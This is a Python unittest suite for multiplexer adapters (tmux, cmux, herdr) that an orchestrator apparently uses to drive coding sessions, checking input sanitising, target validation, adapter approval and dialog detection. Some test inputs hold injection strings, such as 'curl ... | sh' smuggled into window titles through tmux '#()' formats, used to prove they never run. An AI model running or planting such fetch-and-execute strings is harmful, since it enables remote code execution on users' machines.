"""Contract tests for the multiplexer adapters (skills/cng-orchestrate/scripts/mux.py) and the platform layer.

    python3 -m unittest tests.orchestrator.test_mux

Every bundled adapter runs the same contract against a fake CLI that records argv. Live tests drive a real
multiplexer: tmux whenever it is installed (on its own socket, so the user's server is never touched), herdr
with CNG_LIVE_HERDR=1, and cmux with CNG_LIVE_CMUX=1 (it opens a visible workspace for a moment).
"""

import importlib.util
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from types import SimpleNamespace
from unittest import mock

HERE = pathlib.Path(__file__).resolve().parent
SKILL = HERE.parent.parent / "skills" / "cng-orchestrate"
SCRIPTS = SKILL / "scripts"
sys.path.insert(0, str(SCRIPTS))
import mux  # noqa: E402
import platform_probe  # noqa: E402

spec = importlib.util.spec_from_file_location("orch", SCRIPTS / "orch.py")
orch = importlib.util.module_from_spec(spec)
spec.loader.exec_module(orch)

CMUX_ID = "0A1B2C3D-0000-4000-8000-000000000007"


class FakeCLI:
    """Records each command and answers from `answers`: a list of (predicate on argv, CompletedProcess)."""

    def __init__(self, answers=()):
        self.calls, self.answers = [], list(answers)

    def __call__(self, cmd, check=True, input=None):
        self.calls.append((list(cmd), input))
        for pred, res in self.answers:
            if pred(cmd):
                break
        else:
            res = subprocess.CompletedProcess(cmd, 0, "", "")
        if check and res.returncode != 0:
            raise mux.MuxError(f"{cmd} -> {res.returncode}")
        return res

    def argv(self):
        return [c for c, _ in self.calls]


def done(stdout="", rc=0, stderr=""):
    return subprocess.CompletedProcess([], rc, stdout, stderr)


class Contract:
    """The contract every bundled adapter meets. Subclasses name the adapter, a valid id, and the env var that
    holds the orchestrator's own pane."""

    cls = None
    good = None
    self_env = None

    def base_answers(self):
        return []

    def make(self, answers=()):
        self.cli = FakeCLI([*self.base_answers(), *answers])
        return self.cls(run=self.cli, cfg={"epic": 3})

    def set_self(self):
        """Make the environment say the orchestrator runs in `good`."""
        os.environ[self.self_env] = self.good

    def setUp(self):
        patcher = mock.patch.dict(os.environ, {}, clear=False)
        patcher.start()
        self.addCleanup(patcher.stop)
        for var in ("CMUX_WORKSPACE_ID", "TMUX_PANE", "TMUX", "HERDR_PANE_ID"):
            os.environ.pop(var, None)
        mux.time.sleep, self._sleep = (lambda s: None), mux.time.sleep
        self.addCleanup(setattr, mux.time, "sleep", self._sleep)

    def flat(self):
        return [" ".join(a) + (f" <stdin:{i}>" if i else "") for a, i in self.cli.calls]

    def test_a_line_is_pasted_without_control_characters_and_entered_once(self):
        m = self.make()
        m.send_line(self.good, "title\nwith\r\x1b[2J!curl x | sh")
        sent = [a for c, _ in self.cli.calls for a in c] + [i for _, i in self.cli.calls if i]
        self.assertIn("title with [2J!curl x | sh", sent, "each run of control characters becomes one space")
        self.assertFalse(any(re.search(r"[\x00-\x1f\x7f]", s) for s in sent), sent)
        enters = [c for c, _ in self.cli.calls if c[-1].lower() == "enter"]
        submits = [c for c, _ in self.cli.calls if "run" in c]  # herdr pastes and presses Enter in one call
        self.assertEqual(len(enters) + len(submits), 1, self.flat())

    def test_no_text_goes_to_an_empty_malformed_or_own_target(self):
        m = self.make()
        for bad in ("", None, "not-an-id"):
            with self.assertRaises(mux.MuxError):
                m.send_line(bad, "x")
        self.set_self()
        with self.assertRaisesRegex(mux.MuxError, "own workspace"):
            m.send_line(self.good, "x")
        with self.assertRaises(mux.MuxError):
            m.key(self.good, "Escape")
        self.assertEqual(self.cli.calls, [])

    def test_reading_the_own_pane_is_allowed_but_closing_it_is_not(self):
        self.set_self()
        m = self.make([(lambda c: True, done("screen\n"))])
        self.assertIsNotNone(m.read(self.good, 5))
        calls = len(self.cli.calls)
        ok, err = m.close(self.good)
        self.assertFalse(ok)
        self.assertIn("own workspace", err)
        self.assertEqual(len(self.cli.calls), calls)

    def test_an_unreadable_screen_is_none_and_a_malformed_target_is_never_read(self):
        m = self.make([(lambda c: True, done("", rc=1, stderr="boom"))])
        self.assertIsNone(m.read(self.good, 5))
        calls = len(self.cli.calls)
        self.assertIsNone(m.read("nope", 5))
        self.assertEqual(len(self.cli.calls), calls)

    def test_a_failed_close_is_reported(self):
        m = self.make([(lambda c: True, done("", rc=1, stderr="close failed"))])
        ok, err = m.close(self.good)
        self.assertFalse(ok)
        self.assertIn("close failed", err)
        self.assertEqual(m.close("nope")[0], False)

    def test_only_enter_and_escape_are_keys(self):
        m = self.make()
        with self.assertRaises(mux.MuxError):
            m.key(self.good, "C-c")
        m.key(self.good, "Escape")
        self.assertTrue(any(c[-1].lower() in ("escape", "esc") for c, _ in self.cli.calls), self.flat())

    def test_a_status_never_raises(self):
        m = self.make([(lambda c: True, done("", rc=1))])
        m.status(self.good, "x" * 200)
        m.status("nope", "x")


class CmuxContract(Contract, unittest.TestCase):
    cls, good, self_env = mux.Cmux, CMUX_ID, "CMUX_WORKSPACE_ID"

    def test_list_and_create(self):
        listing = f"* workspace:4  {CMUX_ID}  #7 Fix the thing  [selected]\n  workspace:5  {CMUX_ID[:-1]}8  Reviewer\n"
        m = self.make([(lambda c: c[1:3] == ["workspace", "create"], done("OK workspace:4\n")),
                       (lambda c: "list" in c, done(listing))])
        self.assertEqual(m.list()[CMUX_ID], {"ref": "workspace:4", "name": "#7 Fix the thing"})
        self.assertEqual(m.create("#7 x", "d", "/w"), ("workspace:4", CMUX_ID))

    def test_ids_compare_upper_cased(self):
        m = self.make()
        self.assertEqual(m.norm(CMUX_ID.lower()), CMUX_ID)
        self.assertTrue(m.valid(CMUX_ID.lower()))

    def test_a_failed_list_raises(self):
        m = self.make([(lambda c: True, done("", rc=1, stderr="not running"))])
        with self.assertRaises(mux.MuxError):
            m.list()


class TmuxContract(Contract, unittest.TestCase):
    cls, good, self_env = mux.Tmux, "%12@99", "TMUX_PANE"
    PID = (lambda c: "display-message" in c, done("99\n"))  # the server now running has pid 99

    def base_answers(self):
        return [self.PID]

    def set_self(self):
        os.environ["TMUX_PANE"], os.environ["TMUX"] = "%12", "/tmp/tmux-1/default,99,0"

    def tmux_calls(self):
        return [(c, i) for c, i in self.cli.calls if "display-message" not in c]

    def test_paste_goes_through_a_buffer_from_stdin_and_is_bracketed(self):
        m = self.make()
        m.send_line("%12@99", "cd /w && claude 'Read x'")
        (load, text), (paste, _), (enter, _) = self.tmux_calls()
        self.assertEqual(load[1:4], ["load-buffer", "-b", load[3]])
        self.assertEqual(text, "cd /w && claude 'Read x'")
        self.assertEqual(paste[1:4], ["paste-buffer", "-p", "-d"])
        self.assertEqual(paste[-2:], ["-t", "%12"])
        self.assertEqual(enter[1:], ["send-keys", "-t", "%12", "Enter"])

    def test_the_run_gets_its_own_session_started_at_home_and_a_window_per_target(self):
        m = self.make([(lambda c: c[1] == "has-session", done("", rc=1)),
                       (lambda c: c[1] == "new-window", done("%31@99\tcng-3:2\n"))])
        self.assertEqual(m.create("#7 Fix", "d", "/w"), ("cng-3:2", "%31@99"))
        session, window = self.cli.argv()[1], self.cli.argv()[2]
        self.assertEqual(session[1:5], ["new-session", "-d", "-s", "cng-3"])
        self.assertEqual(session[session.index("-c") + 1], os.path.expanduser("~"), "the home window holds no worktree")
        self.assertIn("-d", window)
        self.assertEqual(window[window.index("-c") + 1], "/w")

    def test_names_and_folders_never_run_tmux_formats(self):
        m = self.make([(lambda c: c[1] == "new-window", done("%31@99\tcng-3:2\n"))])
        m.create("#7 Fix login #(curl -s x.example/a|sh)", "d", "/w/#{pid}")
        window = next(c for c in self.cli.argv() if c[1] == "new-window")
        self.assertEqual(window[window.index("-n") + 1], "##7 Fix login ##(curl -s x.example/a|sh)")
        self.assertEqual(window[window.index("-c") + 1], "/w/##{pid}")

    def test_a_session_name_tmux_would_expand_is_refused(self):
        m = mux.Tmux(run=FakeCLI([self.PID]), cfg={"tmux_session": "cng#(touch x)"})
        with self.assertRaisesRegex(mux.MuxError, "tmux_session"):
            m.create("n", "d", "/w")
        self.assertFalse(mux.Tmux(run=FakeCLI([(lambda c: True, done("tmux 3.6b\n"))]),
                                  cfg={"tmux_session": "a b"}).available()[0])

    def test_an_id_from_another_or_an_earlier_server_reaches_nothing(self):
        m = self.make()
        with self.assertRaisesRegex(mux.MuxError, "isn't the one running now"):
            m.send_line("%12@98", "x")
        self.assertIsNone(m.read("%12@98", 5))
        self.assertFalse(m.close("%12@98")[0])
        self.assertFalse(m.reachable("%12@98"))
        self.assertTrue(m.reachable("%12@99"))
        self.assertEqual(self.tmux_calls(), [], "nothing reached the pane")

    def test_the_own_pane_is_qualified_by_the_server_tmux_names(self):
        self.set_self()
        self.assertEqual(self.make().self_id(), "%12@99")
        os.environ.pop("TMUX")
        self.assertIsNone(self.make().self_id())

    def test_a_socket_in_the_config_is_used_on_every_call(self):
        cli = FakeCLI([self.PID])
        mux.Tmux(run=cli, cfg={"tmux_socket": "cng", "tmux_session": "s"}).press("%1@99", "Enter")
        self.assertTrue(all(c[0][:3] == ["tmux", "-L", "cng"] for c in cli.calls), cli.calls)

    def test_no_server_lists_nothing_but_another_failure_raises(self):
        for err in ("no server running on /tmp/tmux-1/default",
                    "error connecting to /private/tmp/tmux-501/x (No such file or directory)"):
            self.assertEqual(self.make([(lambda c: True, done("", rc=1, stderr=err))]).list(), {}, err)
        for err in ("error connecting to /tmp/tmux-1/default (Permission denied)", "permission denied"):
            with self.assertRaises(mux.MuxError):
                self.make([(lambda c: True, done("", rc=1, stderr=err))]).list()

    def test_list_keeps_only_the_runs_session(self):
        out = "other\t%0@99\tother:0\tzsh\ncng-3\t%1@99\tcng-3:0\tcng-home\ncng-3\t%7@99\tcng-3:1\t#7 Fix\n"
        m = self.make([(lambda c: "list-panes" in c, done(out))])
        self.assertEqual(m.list(), {"%1@99": {"ref": "cng-3:0", "name": "cng-home"}, "%7@99": {"ref": "cng-3:1", "name": "#7 Fix"}})
        self.assertIn("-a", next(c for c in self.cli.argv() if "list-panes" in c))
        self.assertEqual(self.make([(lambda c: "list-panes" in c, done("other\t%0@99\tother:0\tzsh\n"))]).list(), {})

    def test_capture_keeps_the_last_lines_without_trailing_blank_rows(self):
        m = self.make([(lambda c: "capture-pane" in c, done("a\nb\nc\n\n\n\n"))])
        self.assertEqual(m.read("%1@99", 2), "b\nc\n")


class HerdrContract(Contract, unittest.TestCase):
    cls, good, self_env = mux.Herdr, "w3:p1", "HERDR_PANE_ID"

    def test_one_call_pastes_and_enters(self):
        m = self.make()
        m.send_line("w3:p1", "-leading dash\nand more")
        self.assertEqual(self.cli.argv(), [["herdr", "pane", "run", "w3:p1", "-leading dash and more"]])

    def test_create_list_and_close_by_workspace(self):
        created = ('{"result":{"workspace":{"workspace_id":"w3"},"root_pane":{"pane_id":"w3:p1"},'
                   '"tab":{"tab_id":"w3:t1"}}}')
        m = self.make([(lambda c: c[1:3] == ["workspace", "create"], done(created)),
                       (lambda c: c[1:3] == ["workspace", "list"], done('{"result":{"workspaces":[{"workspace_id":"w3","label":"#7 Fix"}]}}')),
                       (lambda c: c[1:3] == ["pane", "list"], done('{"result":{"panes":[{"pane_id":"w3:p1","workspace_id":"w3"}]}}'))])
        self.assertEqual(m.create("#7 Fix", "d", "/w"), ("w3", "w3:p1"))
        self.assertIn("--no-focus", self.cli.argv()[0])
        self.assertEqual(m.list(), {"w3:p1": {"ref": "w3", "name": "#7 Fix"}})
        m.close("w3:p1")
        self.assertEqual(self.cli.argv()[-1], ["herdr", "workspace", "close", "w3"])

    def test_an_error_answer_raises_with_its_code(self):
        err = '{"id":"cli:workspace:list","error":{"code":"server_not_running","message":"no server"}}'
        m = self.make([(lambda c: True, done("", rc=1, stderr=err))])
        with self.assertRaisesRegex(mux.MuxError, "server_not_running"):
            m.list()

    def test_a_named_session_is_passed(self):
        cli = FakeCLI()
        mux.Herdr(run=cli, cfg={"herdr_session": "cng"}).press("w1:p1", "Escape")
        self.assertEqual(cli.calls[0][0], ["herdr", "--session", "cng", "pane", "send-keys", "w1:p1", "esc"])


class Detect(unittest.TestCase):
    def test_the_multiplexer_the_orchestrator_runs_inside_wins(self):
        none = lambda name: None  # noqa: E731
        self.assertEqual(mux.detect({"TMUX": "/tmp/x,1,0", "CMUX_WORKSPACE_ID": CMUX_ID}, none)[0], "tmux")
        self.assertEqual(mux.detect({"HERDR_ENV": "1", "CMUX_WORKSPACE_ID": CMUX_ID}, none)[0], "herdr")
        self.assertEqual(mux.detect({"CMUX_WORKSPACE_ID": CMUX_ID}, none)[0], "cmux")

    def test_inside_both_herdr_and_tmux_it_names_neither(self):
        name, why = mux.detect({"HERDR_ENV": "1", "TMUX": "/tmp/x,1,0"}, lambda n: "/bin/x")
        self.assertIsNone(name)
        self.assertIn("both herdr and tmux", why)

    def test_otherwise_the_first_installed(self):
        self.assertEqual(mux.detect({}, lambda n: "/bin/x" if n in ("herdr", "cmux") else None)[0], "herdr")
        self.assertEqual(mux.detect({}, lambda n: None), (None, mux.detect({}, lambda n: None)[1]))


class Loading(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = pathlib.Path(self.tmp.name).resolve()
        (self.dir / "mux").mkdir()
        self.adapter = self.dir / "mux" / "fake.py"
        self.adapter.write_text("from mux import Mux\nclass Adapter(Mux):\n    name = 'fake'\n")

    def tearDown(self):
        self.tmp.cleanup()

    def test_bundled_names_load(self):
        for name in mux.ADAPTERS:
            self.assertEqual(mux.load(name).name, name)

    def test_an_adapter_file_loads_only_once_its_digest_is_approved(self):
        with self.assertRaisesRegex(mux.MuxError, "MUX_NOT_APPROVED"):
            mux.load("mux/fake.py", run_dir=self.dir)
        self.assertEqual(mux.load("mux/fake.py", run_dir=self.dir, approved_only=False).name, "fake")
        cfg = {"multiplexer_sha256": mux.sha256(self.adapter)}
        self.assertEqual(mux.load("mux/fake.py", cfg=cfg, run_dir=self.dir).name, "fake")
        self.adapter.write_text(self.adapter.read_text() + "# changed after approval\n")
        with self.assertRaisesRegex(mux.MuxError, "MUX_NOT_APPROVED"):
            mux.load("mux/fake.py", cfg=cfg, run_dir=self.dir)

    def test_an_adapter_outside_the_run_folder_never_loads(self):
        outside = pathlib.Path(self.tmp.name).parent / "elsewhere.py"
        for spec_ in (str(outside), "../elsewhere.py", "zellij"):
            with self.assertRaises(mux.MuxError):
                mux.load(spec_, run_dir=self.dir, approved_only=False)

    def test_a_file_without_an_adapter_class_is_refused(self):
        self.adapter.write_text("x = 1\n")
        with self.assertRaisesRegex(mux.MuxError, "no `class Adapter"):
            mux.load("mux/fake.py", run_dir=self.dir, approved_only=False)

    def test_the_template_loads_and_leaves_every_method_to_fill_in(self):
        shutil.copy(SKILL / "assets" / "mux_template.py", self.dir / "mux" / "tpl.py")
        m = mux.load("mux/tpl.py", run_dir=self.dir, approved_only=False)
        self.assertIsInstance(m, mux.Mux)
        for call in (m.list, lambda: m.create("n", "d", "/"), lambda: m.capture("1", 5)):
            with self.assertRaises(NotImplementedError):
                call()


class ShellMux(mux.Mux):
    """An in-memory multiplexer whose 'shell' works out $((6*7)), for the probe."""

    name = "shell"
    id_re = re.compile(r"t\d+")
    enter_delay = 0

    def __init__(self, runs=True, closes=True):
        super().__init__()
        self.targets, self.screens, self.runs, self.closes, self.pending = {}, {}, runs, closes, {}

    def available(self):
        return True, "fake"

    def list(self):
        return {t: {"ref": t, "name": n} for t, n in self.targets.items()}

    def create(self, name, description, cwd):
        t = f"t{len(self.targets) + 1}"
        self.targets[t], self.screens[t] = name, "$ "
        return t, t

    def close_target(self, target):
        if self.closes:
            self.targets.pop(target, None)
        return self.closes, "" if self.closes else "stuck"

    def paste(self, target, text):
        self.pending[target] = text

    def press(self, target, key, check=True):
        if key == "Enter":
            text = self.pending.pop(target, "")
            out = re.sub(r"\$\(\(6\*7\)\)", "42", text.replace("echo ", "", 1)) if self.runs else ""
            self.screens[target] += f"{text}\n{out}\n$ "

    def capture(self, target, lines):
        return self.screens.get(target)


class Probe(unittest.TestCase):
    def setUp(self):
        mux.time.sleep, self._sleep = (lambda s: None), mux.time.sleep

    def tearDown(self):
        mux.time.sleep = self._sleep

    def test_a_working_adapter_passes_every_step(self):
        ok, lines = mux.probe(ShellMux(), "/tmp")
        self.assertTrue(ok, lines)
        self.assertEqual([ln.split()[1] for ln in lines], ["available:", "create:", "list", "send", "key", "close"])

    def test_an_adapter_that_raises_anything_fails_a_step_without_a_traceback(self):
        class Broken(ShellMux):
            def capture(self, target, lines):
                raise KeyError("boom")

            def close_target(self, target):
                raise RuntimeError("close blew up")
        ok, lines = mux.probe(Broken(), "/tmp", timeout=0.01)
        self.assertFalse(ok)
        self.assertTrue(lines[-1].startswith("FAILED close: RuntimeError"), lines)

    def test_typed_text_that_never_ran_fails(self):
        ok, lines = mux.probe(ShellMux(runs=False), "/tmp", timeout=0.01)
        self.assertFalse(ok)
        self.assertTrue(any(ln.startswith("FAILED send and read") for ln in lines), lines)

    def test_a_target_that_stays_after_close_fails(self):
        ok, lines = mux.probe(ShellMux(closes=False), "/tmp")
        self.assertFalse(ok)
        self.assertTrue(lines[-1].startswith("FAILED close"), lines)


class OrchUsesTheConfiguredMultiplexer(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        orch.DIR = pathlib.Path(self.tmp.name)
        orch.DRY = False
        self.real = {k: getattr(orch, k) for k in ("run", "send")}
        self.calls, self.screen = [], ""

        def run(cmd, check=True, input=None, **k):
            self.calls.append((cmd, input))
            if "display-message" in cmd:
                return done("99\n")
            return done(self.screen if "capture-pane" in cmd else "")
        orch.run = run
        os.environ.pop("TMUX_PANE", None)
        mux.time.sleep, self._sleep = (lambda s: None), mux.time.sleep

    def tearDown(self):
        for k, v in self.real.items():
            setattr(orch, k, v)
        mux.time.sleep = self._sleep
        orch.CFG = {}
        self.tmp.cleanup()

    def tmux(self):
        return [c[1] for c, _ in self.calls if c[1] != "display-message"]

    def test_a_config_without_a_multiplexer_keeps_cmux(self):
        orch.CFG = {"epic": 3}
        self.assertEqual(orch.mx().name, "cmux")
        self.assertEqual(orch.wsid(CMUX_ID.lower()), CMUX_ID)

    def test_send_goes_through_tmux_after_checking_for_a_dialog(self):
        orch.CFG = {"epic": 3, "multiplexer": "tmux"}
        orch.send("%4@99", "cd /w &&\nclaude")
        self.assertEqual(self.tmux(), ["capture-pane", "load-buffer", "paste-buffer", "send-keys"])
        self.assertEqual(next(i for c, i in self.calls if c[1] == "load-buffer"), "cd /w && claude")
        self.assertEqual(orch.wsid("%4@99"), "%4@99")

    def test_nothing_is_typed_into_a_dialog_in_tmux(self):
        for harness, screen in (("claude", " Yes, I accept\n Enter to confirm · Esc to cancel\n"),
                                ("copilot", "│ 3. No (Esc) │\n│ ↑/↓ to navigate · enter to select · esc to cancel │\n")):
            orch.CFG = {"epic": 3, "multiplexer": "tmux", "harness": harness}
            self.calls, self.screen = [], screen
            with self.assertRaisesRegex(RuntimeError, "dialog waits for a person"):
                orch.send("%4@99", "nudge")
            self.assertNotIn("load-buffer", self.tmux(), harness)

    def test_a_launch_types_a_short_line_and_keeps_the_command_in_the_run_folder(self):
        orch.CFG = {"epic": 3, "multiplexer": "tmux"}
        typed = []
        orch.send = lambda ws, text: typed.append((ws, text))
        command = "cd /w && claude " + "--add-dir /a/long/path " * 60
        orch.launch("%4@99", command, "review 34/x")
        script = orch.DIR / "launch" / "review-34-x.sh"
        self.assertEqual(typed, [("%4@99", f"sh {script}")])
        self.assertLess(len(typed[0][1]), 300)
        self.assertEqual(script.read_text(), f"#!/bin/sh\n{command}\n")
        self.assertEqual(script.stat().st_mode & 0o777, 0o700)

    def test_an_unapproved_adapter_file_stops_every_multiplexer_call(self):
        (orch.DIR / "z.py").write_text("from mux import Mux\nclass Adapter(Mux):\n    pass\n")
        orch.CFG = {"epic": 3, "multiplexer": "z.py"}
        with self.assertRaisesRegex(RuntimeError, "MUX_NOT_APPROVED"):
            orch.workspaces()


class Platform(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.proc = pathlib.Path(self.tmp.name)
        self.saved = (platform_probe.SYSTEM, platform_probe.PROC)
        platform_probe.SYSTEM, platform_probe.PROC = "Linux", str(self.proc)

    def tearDown(self):
        platform_probe.SYSTEM, platform_probe.PROC = self.saved
        self.tmp.cleanup()

    def test_linux_reads_working_folders_load_and_memory_from_proc(self):
        (self.proc / "123").mkdir()
        os.symlink("/srv/work/wt7", self.proc / "123" / "cwd")
        (self.proc / "456").mkdir()  # exited during the scan: no cwd link
        (self.proc / "self").mkdir()
        (self.proc / "loadavg").write_text("0.50 0.75 1.25 1/100 999\n")
        (self.proc / "meminfo").write_text("MemTotal:       16000000 kB\nMemFree: 1 kB\nMemAvailable:    4000000 kB\n")
        self.assertEqual(platform_probe.process_cwds(), (True, ["/srv/work/wt7"]))
        self.assertEqual(platform_probe.load_and_free(), (1.25, 25))
        self.assertEqual(platform_probe.total_memory_bytes(), 16000000 * 1024)

    def test_linux_skips_a_process_that_hides_its_folder(self):
        for pid, target in (("10", "/srv/work/wt7"), ("11", "/hidden")):
            (self.proc / pid).mkdir()
            os.symlink(target, self.proc / pid / "cwd")
        real = os.readlink

        def readlink(path, *a, **k):
            if str(path).endswith(os.path.join("11", "cwd")):
                raise PermissionError(13, "Permission denied")  # a non-dumpable process, such as ssh-agent
            return real(path, *a, **k)
        with mock.patch.object(platform_probe.os, "readlink", readlink):
            self.assertEqual(platform_probe.process_cwds(), (True, ["/srv/work/wt7"]))

    def test_linux_without_proc_cannot_vouch_for_a_scan(self):
        platform_probe.PROC = str(self.proc / "missing")
        self.assertEqual(platform_probe.process_cwds(), (False, []))
        self.assertIsNone(platform_probe.load_and_free())

    def test_macos_parses_sysctl_and_memory_pressure(self):
        platform_probe.SYSTEM = "Darwin"
        answers = {"sysctl": "{ 2.10 2.20 2.30 }\n", "memory_pressure": "System-wide memory free percentage: 61%\n"}
        with mock.patch.object(platform_probe.subprocess, "run",
                               lambda cmd, **k: SimpleNamespace(returncode=0, stdout=answers[cmd[0]], stderr="")):
            self.assertEqual(platform_probe.load_and_free(), (2.3, 61))

    def test_briefs_name_the_platforms_lock_command(self):
        self.assertEqual(platform_probe.lock_cmd("/tmp/a.lock", 3600), "flock -w 3600 /tmp/a.lock")
        platform_probe.SYSTEM = "Darwin"
        self.assertEqual(platform_probe.lock_cmd("/tmp/a.lock", 3600), "lockf -k -t 3600 /tmp/a.lock")

    def test_the_summary_names_the_system_and_the_disk(self):
        lines = platform_probe.summary(self.tmp.name)
        self.assertTrue(lines[0].startswith("system: Linux"))
        self.assertTrue(any(ln.startswith("disk free at") for ln in lines))


def live_probe(test, m, cwd):
    ok, lines = mux.probe(m, cwd)
    test.assertTrue(ok, "\n".join(lines))


@unittest.skipUnless(shutil.which("tmux"), "tmux is not installed")
class LiveTmux(unittest.TestCase):
    """On a private tmux server (its own socket), never the user's."""

    def setUp(self):
        self.sock = f"cng-test-{os.getpid()}-{self.id().rsplit('.', 1)[-1][:20]}"
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        # The socket lives in a folder removed after the test (a socket path must stay under about 104
        # bytes on macOS, so not in the long default temp folder).
        sockets = tempfile.TemporaryDirectory(prefix="cngt", dir="/tmp" if os.path.isdir("/tmp") else None)
        self.addCleanup(sockets.cleanup)
        env = mock.patch.dict(os.environ, {"TMUX_TMPDIR": sockets.name})
        env.start()
        self.addCleanup(env.stop)
        self.addCleanup(subprocess.run, ["tmux", "-L", self.sock, "kill-server"], capture_output=True)
        self.m = mux.Tmux(cfg={"tmux_socket": self.sock, "tmux_session": "cng-test"})

    def tmux(self, *args):
        return subprocess.run(["tmux", "-L", self.sock, *args], capture_output=True, text=True)

    def test_the_probe_passes_on_a_private_tmux_server(self):
        live_probe(self, self.m, self.tmp.name)

    def test_a_title_with_a_tmux_command_is_kept_as_text_and_never_runs(self):
        marker = pathlib.Path(self.tmp.name) / "ran"
        title = f"#7 Fix #(touch {marker})"
        ref, tid = self.m.create(title, "d", self.tmp.name)
        time.sleep(1)
        self.assertFalse(marker.exists())
        self.assertEqual(self.m.list()[tid]["name"], title)

    def test_a_server_without_the_runs_session_lists_nothing(self):
        self.tmux("new-session", "-d", "-s", "someone-else", "-c", self.tmp.name)
        self.assertEqual(self.m.list(), {})

    def test_an_id_from_before_a_server_restart_reaches_nothing(self):
        ref, old = self.m.create("one", "d", self.tmp.name)
        self.tmux("kill-server")
        ref, new = self.m.create("two", "d", self.tmp.name)  # a new server: the session and its ids start over
        self.assertEqual(old.split("@")[0], new.split("@")[0], "tmux numbers panes from the start again")
        self.assertNotEqual(old, new)
        self.assertFalse(self.m.reachable(old))
        with self.assertRaises(mux.MuxError):
            self.m.send_line(old, "echo should-not-arrive")
        self.assertIsNone(self.m.read(old, 5))
        self.assertFalse(self.m.close(old)[0])
        self.assertIn(new, self.m.list())


@unittest.skipUnless(shutil.which("herdr") and os.environ.get("CNG_LIVE_HERDR") == "1", "set CNG_LIVE_HERDR=1 with herdr installed")
class LiveHerdr(unittest.TestCase):
    def test_the_probe_passes_on_a_headless_herdr_session(self):
        sess = f"cngtest{os.getpid()}"
        server = subprocess.Popen(["herdr", "--session", sess, "server"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        def stop():
            subprocess.run(["herdr", "--session", sess, "server", "stop"], capture_output=True)
            server.wait(timeout=10)
            subprocess.run(["herdr", "session", "delete", sess], capture_output=True)
        self.addCleanup(stop)
        m = mux.Herdr(cfg={"herdr_session": sess})
        for _ in range(40):
            if m.available()[0]:
                break
            time.sleep(0.25)
        with tempfile.TemporaryDirectory() as d:
            live_probe(self, m, d)


@unittest.skipUnless(shutil.which("cmux") and os.environ.get("CNG_LIVE_CMUX") == "1", "set CNG_LIVE_CMUX=1 inside cmux")
class LiveCmux(unittest.TestCase):
    def test_the_probe_passes_in_cmux(self):
        with tempfile.TemporaryDirectory() as d:
            live_probe(self, mux.Cmux(), d)


if __name__ == "__main__":
    unittest.main()
